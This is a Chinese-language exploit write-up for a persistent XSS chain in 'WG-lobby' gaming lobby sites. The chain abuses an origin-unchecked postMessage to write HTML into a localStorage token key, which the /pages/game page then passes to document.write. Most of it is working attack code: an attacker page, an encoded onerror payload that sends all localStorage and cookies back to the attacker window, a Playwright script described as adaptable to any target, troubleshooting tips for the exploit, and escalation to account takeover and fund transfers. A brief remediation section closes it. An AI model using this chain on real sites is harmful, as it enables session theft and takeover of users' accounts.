# WG-lobby 系大厅 SPA：跨源 UPDATE_TOKEN_BY_RES 写 localStorage + /pages/game document.write → 同源持久 XSS

## 0. 一句话

任意第三方页一条跨源 `postMessage` 把任意 HTML 写进受害者 `localStorage` 的持久化令牌键，再把被打开的窗口导航到 `/pages/game/index.html?keyType=html&storageKey=<该键>`，页面把存储值**原样 document.write**，脚本即在目标源内执行 → 读取明文 `session_key/jwt_token` 或代发同源请求 = 零点击账号接管。

## 1. 前置条件（缺一不成）

1. 目标是 WG-lobby 同族大厅（Vite 分包，`/assets/theme-0/chunk-closure-startup.*.js`，路径含 `/home/claim`、`/pages/game/index.html`、`/hall/api/gohal/bffApi`）。
2. 受害者**已登录**：`localStorage['web__lobby__persisted__token']` 中存在 `tokenInfos`。游客态（无 tokenInfos）该消息**不会写键**，也不会执行——这是最常见的"打不动"原因。
3. 受害者访问验证者控制的页面（任意源即可；只需能 `window.open` 目标页且能设置该窗口的 `location`）。
4. 目标无 CSP / 无 X-Frame-Options（`/pages/game/index.html`、`/home/claim` 实测均无）。

## 2. 静态判据（30 秒）

```bash
# 两个页面都应为 200 且无安全头
curl -sD- -o /tmp/game.html "https://<TARGET>/pages/game/index.html"
curl -sD- -o /dev/null      "https://<TARGET>/home/claim"
# 判据：无 Content-Security-Policy、无 X-Frame-Options

# sink 在 game 页（明文可见，未混淆）
grep -n "storageKey\|keyType\|document.write" /tmp/game.html
```

sink 原文形态：

```js
var urlParams  = new URLSearchParams(location.search)
var keyType    = urlParams.get('keyType')      // 'html' 分支 = document.write
var storageKey = urlParams.get('storageKey')
var storedValue = localStorage.getItem(storageKey)

if (storedValue) {
  localStorage.removeItem(storageKey)          // 一次性消费
  if (keyType === 'html') {
    document.write(storedValue)                // ← 无编码
    document.close()
  } else if (isValidUrl(storedValue)) {        // 另一分支只做 http(s)+host 校验
    window.location.href = storedValue
  }
  return
}
```

写入原语在大厅启动包里：

```bash
grep -o "eventType===\"onBroadcast\"" -A3 -B3 /tmp/startup.js
grep -o "yS(r.type).emit(r.payload)" /tmp/startup.js
```

判据：`eventType === 'onBroadcast'` 分支存在，且**没有** `e.origin !== location.origin` 之类的比较，随后 `yS(r.type).emit(r.payload)` 直接进内部事件总线 → `UPDATE_TOKEN_BY_RES` 的处理函数把 `payload.token / payload.newjwt` 合并写回持久化令牌键。

## 3. 利用链（验证者页 attack.html）

```html
<!doctype html><meta charset="utf-8"><body>
<script>
window.__w = null; window.__inbox = [];
window.addEventListener('message', e => window.__inbox.push({o: e.origin, d: String(e.data).slice(0, 4000)}));

// ① 打开目标大厅，拿到句柄（窗口名 'tgt'）
window.__open = () => { window.__w = window.open('https://<TARGET>/home/claim', 'tgt'); return !!window.__w; };

// ② 跨源写原语：不需要任何 origin 权限
window.__fire = pl => window.__w.postMessage(JSON.stringify({
  eventType: 'onBroadcast',
  type: 'UPDATE_TOKEN_BY_RES',
  payload: { token: pl, newjwt: 'JWTXX' }   // 全字段都会被落进 localStorage
}), '*');

// ③ 只能由验证者页导航（跨源读不到 localStorage，但能设置 location）
window.__nav = u => { window.__w.location = u; return true; };
</script>
```

payload 编码要点（实测踩坑）：

```js
// JSON.stringify 会转义双引号，属性值只能用单引号；
// onerror 内部的字符串不要再用单引号，用 String.fromCharCode 拼。
const JS = "(function(){var k=Object.keys(localStorage);var d={};for(var i=0;i<k.length;i++){var v=localStorage.getItem(k[i]);if(v){d[k[i]]=v.slice(0,300)}}"
         + "var m={n:String.fromCharCode(77,65,82,75),u:location.href,ls:d,ck:document.cookie};"
         + "window.name=String.fromCharCode(87,73,78);"
         + "if(window.opener){window.opener.postMessage(JSON.stringify(m),String.fromCharCode(42))}})()";
const PAYLOAD = `<img src=x11017f onerror='${JS}'>`;
const GAME = 'https://<TARGET>/pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__token';
```

## 4. Playwright 复现脚本（headless，可改造为任意目标）

```python
import json, os, time, threading, http.server, urllib.parse
from playwright.sync_api import sync_playwright

BASE   = os.getcwd()                      # attack.html 所在目录
HOST   = os.environ.get('TARGET_HOST', '<TARGET>')   # 例：uuyl10.com
TOKENK = 'web__lobby__persisted__token'
GAME   = f'https://{HOST}/pages/game/index.html?keyType=html&storageKey={TOKENK}'

class H(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **k): super().__init__(*a, directory=BASE, **k)
    def log_message(self, *a): pass

srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), H); PORT = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()

# 可选：仅在测量阴性对照时用 init script 伪造登录态；真实打点不需要
SEED = """(()=>{try{if(location.hostname!=='%s')return;var k='%s';
 if(!localStorage.getItem(k))localStorage.setItem(k,JSON.stringify({tokenInfos:{session_key:'SK',jwt_token:'JWT',userkey:'UK'},expiredUrlToken:''}));
}catch(e){}})()""" % (HOST, TOKENK)

JS = ("(function(){var k=Object.keys(localStorage);var d={};for(var i=0;i<k.length;i++){var v=localStorage.getItem(k[i]);if(v){d[k[i]]=v.slice(0,300)}}"
      "var m={n:String.fromCharCode(77,65,82,75),u:location.href,ls:d,ck:document.cookie};window.name=String.fromCharCode(87,73,78);"
      "if(window.opener){window.opener.postMessage(JSON.stringify(m),String.fromCharCode(42))}})()")
PAYLOAD = "<img src=xMark onerror='%s'>" % JS

pu = urllib.parse.urlparse(os.environ.get('HTTP_PROXY', ''))
proxy = {'server': f'http://{pu.hostname}:{pu.port}', 'bypass': '127.0.0.1,localhost'} if pu.hostname else None
if proxy and pu.username: proxy['username'], proxy['password'] = pu.username, pu.password

with sync_playwright() as p:
    br = p.chromium.launch(headless=True, chromium_sandbox=False, proxy=proxy,
                           args=['--no-sandbox', '--disable-popup-blocking'])
    ctx = br.new_context(ignore_https_errors=True)
    # ctx.add_init_script(SEED)   # 只有阴性对照/离线复算才需要伪造登录态
    ctx.route('**/*', lambda r: r.continue_() if (HOST in r.request.url or '127.0.0.1' in r.request.url) else r.abort())
    atk = ctx.new_page()
    atk.goto(f'http://127.0.0.1:{PORT}/attack.html', wait_until='domcontentloaded')
    with ctx.expect_page(timeout=30000) as pi:
        atk.evaluate("()=>window.__open()")
    tgt = pi.value
    reqs = []
    tgt.on('request', lambda r: reqs.append(r.url) if HOST in r.url else None)
    tgt.wait_for_load_state('domcontentloaded', timeout=60000)
    time.sleep(12)
    print('token_before =', tgt.evaluate(f"()=>localStorage.getItem('{TOKENK}')"))
    atk.evaluate("pl=>window.__fire(pl)", PAYLOAD)     # ① 写原语
    time.sleep(2.5)
    print('token_after  =', tgt.evaluate(f"()=>localStorage.getItem('{TOKENK}')"))
    atk.evaluate("u=>window.__nav(u)", GAME)           # ② 导航到 sink
    for _ in range(20):
        time.sleep(2)
        if atk.evaluate("()=>window.__inbox.length"): break
    print('inbox   =', atk.evaluate("()=>window.__inbox"))
    print('target  =', tgt.evaluate("()=>({u:location.href,t:document.title,n:window.name})"))
    print('game reqs =', [r for r in reqs if '/pages/game/' in r])
    br.close()
srv.shutdown()
```

## 5. 判据（三级）

| 级别 | 观测点 | 通过条件 |
|---|---|---|
| 写原语 | `tgt.evaluate(localStorage.getItem('web__lobby__persisted__token'))` | `tokenInfos.session_key` 变成注入 HTML 原文 |
| sink 生效 | 目标页网络请求 | 出现注入串里的资源请求，如 `https://<TARGET>/pages/game/xMark` |
| 执行 + 外发 | 验证者页 `__inbox` | 收到 `origin=https://<TARGET>` 的消息，内含全量 localStorage；`window.name` 被改写 |

阴性对照（必做，排除假阳性）：同一流程把 token 换成纯文本 `BENIGN_NO_HTML`，或 `storageKey` 指向已存在的非 HTML 键（如 `web__lobby__persisted__language`）/ 不存在的键 → `document.title` 仍为 `game loading...`、无注入资源请求、无回传。

## 6. 失败原因排查

- **受害者未登录** → 键不存在或没有 `tokenInfos`，UPDATE_TOKEN_BY_RES 不落键。先打 `/home/claim` 确认已登录。
- **payload 引号被 JSON 吃掉** → 注入串里出现双引号，`onerror` 属性截断。属性用单引号，内部字符串用 `String.fromCharCode`。
- **想从验证者页直接读 localStorage** → 跨源读不到，必须让验证者页设置 `w.location`；否则会被误判为"不执行"。
- **被 window.open 拦截** → chromium 加 `--disable-popup-blocking`，或改为用户点击触发；不要用 iframe 代替（iframe 内导航同样可行，但 opener 关系需另验）。
- **sink 只执行一次** → 页面 `removeItem` 消费掉了注入值，二次导航无内容；重测要重新跑一次写原语。
- **目标有 CSP** → 该链在无 CSP 的静态子域/静态页有效；若主站下发了 CSP，改找同源内同样 `document.write` 的静态页。
- **回传被 route 拦截误伤** → 只放行目标域与 127.0.0.1，其余 abort，否则假阴性。

## 7. 影响与升级路径

- 读到明文 `tokenInfos.session_key / jwt_token / userkey` → 直接以受害者身份调 `/hall/api/gohal/bffApi`、查余额/账变、提现鉴权链。
- 也可在目标源内直接 `fetch` 同源接口（无需外传 token），做转账/改资料等动作。
- 与同族其它缺 origin 校验的 postMessage 分支（如维护页 innerHTML、iframe 模式 `targetOrigin='*'` 外发 tokenInfos）组合可做定向钓鱼投递链。

## 8. 修复视角

1. 所有 `message` 监听必须校验 `e.origin === location.origin`（或白名单），并校验 `eventType/type` 与 payload schema。
2. 禁止把 localStorage 值 `document.write` 进文档；`keyType=html` 分支要么删除，要么先做 HTML 转义。
3. 下发 `Content-Security-Policy`（至少禁 `unsafe-inline`）+ `X-Frame-Options`，降低可组合性。